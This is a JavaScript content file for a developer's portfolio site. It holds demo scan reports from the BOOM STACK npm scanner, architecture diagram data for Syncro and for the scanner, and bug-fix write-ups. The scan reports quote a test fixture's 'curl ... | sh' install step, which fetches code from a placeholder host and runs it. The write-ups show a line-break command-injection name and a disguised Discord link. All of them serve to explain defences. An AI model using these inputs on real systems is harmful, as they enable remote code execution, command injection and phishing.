/* Everything on the site that changes without touching the design. */

// Trailers. To swap a film, replace the files in video/ or change the names here. Nothing loads until somebody presses play.
// "note" is the line under the window. Leave a project out and its window says "Trailer soon".
const TRAILERS = {
  syncro: { video: 'video/syncro.mp4', poster: 'video/syncro.jpg', alt: 'A frame from the Syncro trailer: at night, an owl pushes an envelope through the letterbox of a blue door with a Discord sign.', length: '61 seconds', peek: 'video/syncro-peek.mp4' },
  boomstack: { video: 'video/boomstack.mp4', poster: 'video/boomstack.jpg', alt: 'A frame from the BOOM STACK trailer: the logo, and the words Stop it before it runs.', length: '98 seconds', note: 'The terminal in the trailer shows an early version, and the scanner does more now. The AI part works too, as long as an app sends its calls through it.', peek: 'video/boomstack-peek.mp4' },
};

// Three real scans. "report" is copied from docs/demo.md in the BoomStack repository, with lines left out where it says "...".
const SCANS = [
  { name: 'express@5.2.1', score: .1, says: "This is the real Express. It scores a little because it loads a network module, which you'd expect from a web framework.", report: `$ boomstack scan express@5.2.1
Integrity: sha512 verified against registry.npmjs.org
Advisory:  OSV: no advisories for express@5.2.1
Verdict:   <b>ALLOW</b>   rule default, policy default-0.2 (builtin)
Risk:      0.10 of 1, band low   (warn at 0.40, block at 0.75; placeholder thresholds)
...
Findings: 3 (1 counted in the score)
  LOW      net.outbound  package/lib/application.js:19
           The code loads a network module.
           > var http = require('node:http');` },
  { name: 'expresz@1.0.0', score: .49, says: 'We made this one for testing. Its code is harmless, but the name is one letter off express, so it got a warning, and a warning nobody confirms counts as a block.', report: `$ boomstack scan demo/fixtures/expresz-1.0.0.tgz
Integrity: computed (sha512) from the local file, not checked against a registry
Advisory:  local file: not looked up, because its name is only its own claim
Verdict:   <b>WARN</b> -> BLOCK (not confirmed: scan does not install)   rule warn-high, policy default-0.2 (builtin)
Risk:      0.49 of 1, band high   (warn at 0.40, block at 0.75; placeholder thresholds)
...
Findings: 1 (1 counted in the score)
  HIGH     name.edit_distance  name
           The name is one edit away from the popular package 'express'.
           > expresz vs express (distance 1)` },
  { name: 'install-remote@1.0.0', score: 1, says: 'We made this one too, as a worst case. Its install script downloads code from the internet and runs it right away.', report: `$ boomstack scan demo/fixtures/bs-fixture-install-remote-1.0.0.tgz
Verdict:   <u>BLOCK</u>   rule block-critical, policy default-0.2 (builtin)
Risk:      1.00 of 1, band critical   (warn at 0.40, block at 0.75; placeholder thresholds)
...
  CRITICAL hooks.remote_exec  package/package.json:6  [runs at install]
           An install script downloads code and runs it straight away.
           > curl -s http://192.0.2.1/x.sh | sh
...
Exit code 4: blocked by policy` },
];

// Architecture diagrams, drawn by diagram.js. "at" is the place on the grid (row / column), "phone" the same on a small screen.
// "own" means it is code from the project, so the name is heavy. A wire is "from>to", then the sides it joins on a wide screen and on a phone.
const DIAGRAMS = {
  syncro: {
    nodes: {
      gh: { name: 'GitHub', says: 'Sends a webhook for every push and pull request.', at: '1/1', phone: '1/1' },
      gw: { name: 'API Gateway', says: 'Lets through two requests a second, plus short bursts.', at: '1/2', phone: '2/1' },
      fn: { own: 1, name: 'Webhook handler', says: 'A Lambda that checks the signature, claims the delivery, gets the line counts from GitHub and posts the message.', at: '1/3/2/5', phone: '3/1' },
      dc: { name: 'Discord', says: "The message only goes to that team's channel.", at: '1/5', phone: '4/1' },
      rj: { own: 1, name: 'Recovery job', says: 'Runs every ten minutes and asks GitHub to resend what failed.', at: '2/1', phone: '1/2' },
      os: { own: 1, name: 'Off switch', says: 'Shuts the API down when a flood goes on for hours, or sooner if it is huge.', at: '2/2', phone: '2/2' },
      sm: { name: 'Parameter Store', says: 'Keeps the keys and Discord addresses encrypted.', at: '2/3', phone: '3/2' },
      dd: { name: 'DynamoDB', says: 'One table for claims, teams and history.', at: '2/4', phone: '4/2' },
      db: { own: 1, name: 'Dashboard', says: 'A React app where teams sign in and pick their repos and channel.', at: '2/5', phone: '5/2' },
    },
    wires: ['gh>gw rl bt', 'gw>fn rl bt', 'fn>dc rl bt', 'fn>sm bt rl', 'fn>dd bt rl', 'rj>gh tb lr', 'os>gw tb lr', 'db>dd lr tb'],
    cases: [
      { name: 'A normal push', rest: 1, on: 'gh>gw gw>fn fn>sm fn>dd fn>dc', says: "GitHub sends a signed webhook. The handler checks the signature, claims the delivery so it can't be handled twice, asks GitHub for the line counts and then posts the message to that team's channel." },
      { name: 'A fake webhook', on: 'gw>fn fn>sm', stop: 'fn', says: "Anyone who finds the address can send requests to it, but without the right signature they get a 401 before the message is even parsed. Nothing gets saved or posted." },
      { name: 'Sent twice', on: 'gh>gw gw>fn fn>sm fn>dd', stop: 'dd', says: 'Both copies try to write the same claim, and DynamoDB only accepts one of them. The other one finds out that the delivery is already being handled and stops there.' },
      { name: 'Crashes halfway', on: 'gh>gw gw>fn! rj>gh', bad: 'fn', says: "The claim expires after 60 seconds, which means a run that died can't block the message forever. GitHub lists the webhook as failed, the recovery job asks for it again, and this time a new run can claim it." },
      { name: 'Discord is down', on: 'gh>gw gw>fn fn>sm fn>dd fn>dc! rj>gh', bad: 'dc', says: "The handler retries short hiccups right away. If that doesn't help, it returns an error so that GitHub lists the webhook as failed, and the recovery job gets it sent again later. It tries that up to five times over about 21 hours." },
      { name: "The keys can't be read", on: 'gh>gw gw>fn fn>sm! rj>gh', bad: 'sm', says: "Without the secret the handler can't check any signatures and has to reject everything until it can read the secret again. After that, the recovery job gets the rejected webhooks resent." },
      { name: 'Somebody floods it', on: 'os>gw', stop: 'gw', says: 'Past two requests a second, API Gateway answers with a 429 and the handler never runs. If it goes on for three hours, or gets really big, an alarm shuts the API down. I turn it back on by hand, and then whatever failed in the last day gets sent again.' },
    ],
  },
  cloud: {
    nodes: {
      go: { name: 'A push', says: 'You push code and ask for a build.', at: '1/1', phone: '1/1/2/3' },
      ap: { name: 'API server', says: 'Checks who you are and keeps track of the builds.', at: '1/2', phone: '2/1/3/3' },
      qu: { name: 'Queue', says: "Holds builds until a worker is free, so a rush doesn't take the server down.", at: '1/3', phone: '3/1/4/3' },
      wk: { name: 'Workers', says: 'Run each build in its own Docker container, with hard limits on CPU, memory and time.', at: '1/4', phone: '4/1/5/3' },
      lo: { name: 'Live logs', says: 'Show up in your browser line by line while the build runs.', at: '1/5', phone: '5/1/6/3' },
    },
    wires: ['go>ap rl bt', 'ap>qu rl bt', 'qu>wk rl bt', 'wk>lo rl bt'],
    cases: [{ rest: 1, on: 'go>ap ap>qu qu>wk wk>lo' }],
  },
  boomstack: {
    nodes: {
      r1: { name: 'npm registry', says: 'Lists the versions that exist.', at: '1/1', phone: '1/2' },
      ov: { name: 'OSV', says: 'A public list of known malware.', at: '1/2', phone: '2/2' },
      r2: { name: 'npm registry', says: 'Sends the package file.', at: '1/3', phone: '3/2' },
      rs: { own: 1, name: 'Resolve', says: 'Turns the name you typed into one exact version.', at: '2/1', phone: '1/1' },
      lu: { own: 1, name: 'Look up', says: 'Checks if that version is already known to be malicious.', at: '2/2', phone: '2/1' },
      dl: { own: 1, name: 'Download', says: 'Loads the file into memory, up to a size limit.', at: '2/3', phone: '3/1' },
      vf: { own: 1, name: 'Verify', says: "Compares the file with the registry's hash.", at: '2/4', phone: '4/1/5/3' },
      rd: { own: 1, name: 'Read', says: 'Turns the code into a syntax tree without running it.', at: '2/5', phone: '5/1/6/3' },
      ju: { own: 1, name: 'Judge', says: 'Looks at the install scripts, code, name, history and dependencies.', at: '3/1', phone: '6/1/7/3' },
      sc: { own: 1, name: 'Score', says: 'Turns the findings into a number from 0 to 1.', at: '3/2', phone: '7/1/8/3' },
      de: { own: 1, name: 'Decide', says: 'Warns from 0.40 and blocks from 0.75.', at: '3/3', phone: '8/1/9/3' },
      go: { own: 1, name: 'Install', says: 'Only happens if you asked for it, with install scripts off.', at: '3/4', phone: '9/1' },
      lg: { own: 1, name: 'Log', says: 'Writes a line for every run, whatever the result was.', at: '3/5', phone: '10/1' },
      np: { name: 'npm', says: 'Does the actual installing.', at: '4/4', phone: '9/2' },
      ev: { name: 'events.log', says: 'A file on your own machine.', at: '4/5', phone: '10/2' },
    },
    wires: ['r1>rs bt lr', 'ov>lu bt lr', 'r2>dl bt lr', 'rs>lu rl bt', 'lu>dl rl bt', 'dl>vf rl bt', 'vf>rd rl bt', 'rd>ju bt bt', 'ju>sc rl bt', 'sc>de rl bt', 'de>go rl bt', 'go>lg rl bt', 'go>np bt rl', 'lg>ev bt rl', 'rs>de bt ll skip', 'lu>de bt ll skip', 'vf>de bt ll skip', 'de>lg tt ll skip'],
    cases: [
      { name: 'A clean package', rest: 1, on: 'r1>rs rs>lu ov>lu lu>dl r2>dl dl>vf vf>rd rd>ju ju>sc sc>de de>go go>np go>lg lg>ev', says: 'Every check passes and the score stays under 0.40, which is an Allow. npm only runs if you asked for the install, and even then the install scripts stay switched off.' },
      { name: 'Known malware', on: 'r1>rs rs>lu ov>lu lu>de de>lg lg>ev', stop: 'lu', says: "OSV already lists that exact version as malicious, so it gets blocked before anything is downloaded." },
      { name: "OSV doesn't answer", on: 'r1>rs rs>lu ov>lu! lu>dl r2>dl dl>vf vf>rd rd>ju ju>sc sc>de de>lg lg>ev', bad: 'ov', says: "If there's a saved answer from the last seven days, it uses that. If there isn't, the scan carries on but counts as incomplete, and an incomplete scan can't end in a clean Allow. You get a warning instead, or a block in CI." },
      { name: 'A swapped file', on: 'r1>rs rs>lu ov>lu lu>dl r2>dl dl>vf vf>de de>lg lg>ev', stop: 'vf', says: "It's blocked without ever being opened, because the file doesn't match the hash that the registry published." },
      { name: 'The registry is down', on: 'r1>rs! rs>de de>lg lg>ev', bad: 'r1', says: "It couldn't check anything, and it tells you that. You get a warning, or a block if it's running in CI, but never a clean result." },
      { name: 'It takes too long', on: 'r1>rs rs>lu ov>lu lu>dl r2>dl dl>vf vf>rd rd>ju ju>sc sc>de de>lg lg>ev', stop: 'rd', says: "After five minutes (or a bit longer for a lot of Python) it stops collecting and judges whatever it has found so far. That makes the scan incomplete, and an incomplete scan can't pass as clean." },
      { name: 'npm gets another file', on: 'r1>rs rs>lu ov>lu lu>dl r2>dl dl>vf vf>rd rd>ju ju>sc sc>de de>go go>np! go>lg lg>ev', bad: 'np', says: "npm downloads the package again, and that could be a different file. That's why it gets the hash of the scanned one and refuses anything else, and afterwards the scanner compares the installed files as well." },
    ],
  },
};

// GitHub activity. The page asks for fresh numbers on every visit; this saved copy is the fallback.
const GITHUB = {
  user: 'BuggyPratiK', from: '2025-12-21', to: '2026-12-24', total: 357, savedOn: '24 December 2026',
  days: { '2026-01-11': 9, '2026-04-18': 2, '2026-04-19': 3, '2026-05-27': 8, '2026-09-07': 1, '2026-09-08': 3, '2026-10-03': 1, '2026-10-24': 1, '2026-10-25': 4, '2026-11-07': 1, '2026-11-08': 7, '2026-11-09': 1, '2026-11-10': 6, '2026-11-13': 18, '2026-11-14': 3, '2026-11-15': 39, '2026-11-16': 12, '2026-11-18': 33, '2026-11-19': 2, '2026-11-21': 8, '2026-11-22': 3, '2026-12-06': 2, '2026-12-07': 17, '2026-12-08': 23, '2026-12-09': 43, '2026-12-10': 26, '2026-12-23': 81 },
};

// icon : name : projects that use it (s = Syncro, b = BOOM STACK, c = planned for the cloud build system, p = this site)
const SKILLS = {
  'Languages': 'typescript:TypeScript:sc, javascript:JavaScript, python:Python:b, gnubash:Bash, cplusplus:C++, openjdk:Java',
  'Backend': 'nodedotjs:Node.js:sc, express:Express, socketdotio:WebSockets:c, jsonwebtokens:JWT:s',
  'Databases': 'amazondynamodb:DynamoDB:s, postgresql:PostgreSQL:c, mongodb:MongoDB, redis:Redis:c, cloudflare:Cloudflare D1:p',
  'Cloud and DevOps': 'amazonwebservices:AWS:s, awslambda:Lambda:s, amazonapigateway:API Gateway:s, cloudflareworkers:Cloudflare Workers:p, docker:Docker:sc, githubactions:GitHub Actions:sb, linux:Linux',
  'Frontend': 'react:React:s, nextdotjs:Next.js:c, tailwindcss:Tailwind CSS:s, html5:HTML:s, css3:CSS:s',
  'Tools': 'git:Git:sbc, jest:Jest:s, pytest:pytest:b, postman:Postman, prisma:Prisma, neovim:Neovim, archlinux:Arch Linux',
};

// Proof of work. "g" is the character that stands for the bug.
const SY='https://github.com/BuggyPratiK/Syncro/commit/',BS='https://github.com/spongebob2005/BoomStack/commit/';
// "x" is a small picture of the bug that switches between before and after the fix: what to show, then a line for each
const POSTS=[
{id:'lost-reply',g:'?',t:'Syncro took its own claim for a duplicate',p:'Syncro',c:SY+'6a657db',b:`
<p>GitHub can deliver the same webhook twice. To keep your team from getting two messages, Syncro claims the delivery's ID with a conditional write in DynamoDB before it does anything else, and if the ID is already taken, it stops there.</p>
<p>The problem came up when that write worked but DynamoDB's reply got lost on the way back. The AWS SDK couldn't tell that it had worked and retried on its own, but by then the ID was taken, because the first try had taken it. Syncro thought it was looking at a duplicate and dropped the event without any error.</p>
<p>I fixed it by putting a random ID on every claim. When the condition fails, DynamoDB can send back the item that's already there. Syncro looks at the ID on it, and if it's the one it just wrote, it carries on.</p>
<pre><i>// the write asks for the existing item if its condition fails</i>
const claimId = randomUUID();
...
return oldItem(error.Item)?.claim_id === <b>claimId</b>;</pre>`},
{id:'line-break',g:'$',t:'A $ in my regex let a line break through',p:'BOOM STACK',c:BS+'5f1a195',x:[`<code class="cmd">npm.cmd install left-pad<b class="brk" title="A line break">↵</b><span class="cut">@1.3.0 --ignore-scripts</span></code>`,
 'The name passes the check, but cmd.exe stops reading at the line break, so npm never gets the flag.', 'The check now refuses the name because it ends in a line break, so npm never starts.'],b:`
<p>When BOOM STACK installs an npm package, it adds <code>--ignore-scripts</code> so the package can't run its own code during the install. Back then, that flag came after the package name in the command.</p>
<p>I was checking package names with a regex that ended in <code>$</code>. What I'd missed is that in Python, <code>$</code> also matches just before a line break at the end of the text, which means a name with a line break on the end still passed. That matters on Windows, because cmd.exe treats a line break as the end of the command and cuts off everything after the name, including the flag.</p>
<p>The fix was to use <code>\\Z</code>, which only matches at the very end. I changed it everywhere a pattern checks a name, a version, a host or an npm argument.</p>
<pre><u>- r"^[A-Za-z0-9@/._~:=+-]+$"</u>
<b>+ r"^[A-Za-z0-9@/._~:=+-]+\\Z"</b></pre>`},
{id:'fake-link',g:'[',t:'Anyone could post a fake link through a pull request title',p:'Syncro',c:SY+'55e1eda',x:[`<div class="msg"><span>PR #12 opened - acme/website</span><b><i class="shown">Read the docs</i><i class="typed">[Read the docs](https://evil.example)</i></b></div>`,
 'This looks like a normal link to the docs, and the message hides where it really goes.', 'Now the title shows up exactly the way it was typed, address included.'],b:`
<p>When someone opens a pull request, Syncro posts its title in the team's Discord. On a public repo that someone can be anybody, and Discord turns <code>[text](url)</code> into a link that shows the text and hides the address. Someone your team has never heard of could write a title like that, and Syncro would post the disguised link for them under its own name.</p>
<p>Now everything that a GitHub user wrote goes through one function that escapes Discord's formatting and removes invisible characters. Plain web addresses can still be clicked, since Discord shows those in full anyway. Syncro's messages can't ping anyone either, whatever somebody puts in a title.</p>
<pre>function escapeFormatting(text: string): string {
  return text.replace(<b>/[\\\\\`*_~|[\\]&lt;&gt;]/g</b>, "\\\\$&amp;");
}</pre>`},
{id:'deep-nesting',g:'{',t:'A deeply nested file could crash the scanner',p:'BOOM STACK',c:BS+'6671025',b:`
<p>If the code in a JavaScript file is nested deeply enough, the parser runs out of stack. Usually Python would raise an exception that I could catch, but this parser does its recursion in native code, and the whole process just died.</p>
<p>That's about the worst thing a security scanner can do, because you don't get a verdict and there's nothing in the audit log either.</p>
<p>Python only lets you choose the stack size for new threads, so I moved the parsing into a thread of its own and gave it a stack big enough for the largest file the scanner accepts.</p>
<pre>stack_mb = min(limits.max_file_mb * <b>64</b>, 255)
threading.stack_size(stack_mb * 1024 * 1024)
worker = threading.Thread(target=work, daemon=True)</pre>`},
{id:'big-commit',g:'+',t:'Very large commits never made it to Discord',p:'Syncro',c:SY+'bbb43f0',b:`
<p>Syncro used to save a push's commits in DynamoDB and then send the Discord message. DynamoDB won't store an item over 400 KB though, and a commit that touches thousands of files can be bigger than that. When the save failed, the message never went out, and retrying didn't help because every retry started with the same save.</p>
<p>I swapped the two around, since the message is what the team actually needs and the saved copy is just nice to have. Syncro also trims long commits before saving them now, and if a save still fails, it logs the error and carries on.</p>
<pre>const MAX_STORED_MESSAGE_CHARS = <b>10_000</b>;
const MAX_STORED_FILES = <b>300</b>;</pre>`},
{id:'taking-turns',g:'…',t:'One busy team could delay everyone else',p:'Syncro',c:SY+'d95a2d2',x:[`<div class="turns">${Array.from({ length: 13 }, (_, i) => `<i style="--a:${i};--b:${i === 12 ? 1 : i ? i + 1 : 0}"></i>`).join('')}<span>This run</span><span>Later</span></div>`,
 "One team has twelve waiting, so another team's message (the green one) doesn't fit in this run.", 'Every team gets one message in first, so the green one goes out in this run.', 'I drew this with room for eight messages, but the real job can take 50 per run.'],b:`
<p>There's a job that runs every ten minutes and gets failed messages sent again. All the teams share it, and it can only ask for 50 messages per run. If one team had hundreds of failures, it could fill several runs in a row while another team's single message sat waiting.</p>
<p>I changed it so that teams take turns. The job now takes one message from each team, then a second one from each, and keeps going until the run is full. If your team only has one failed message, it doesn't have to wait for somebody else's backlog anymore.</p>
<pre>const turn = counts.get(delivery.installation_id) ?? 0;
counts.set(delivery.installation_id, turn + 1);
...
.sort((a, b) => <b>a.turn - b.turn</b>)</pre>`}];
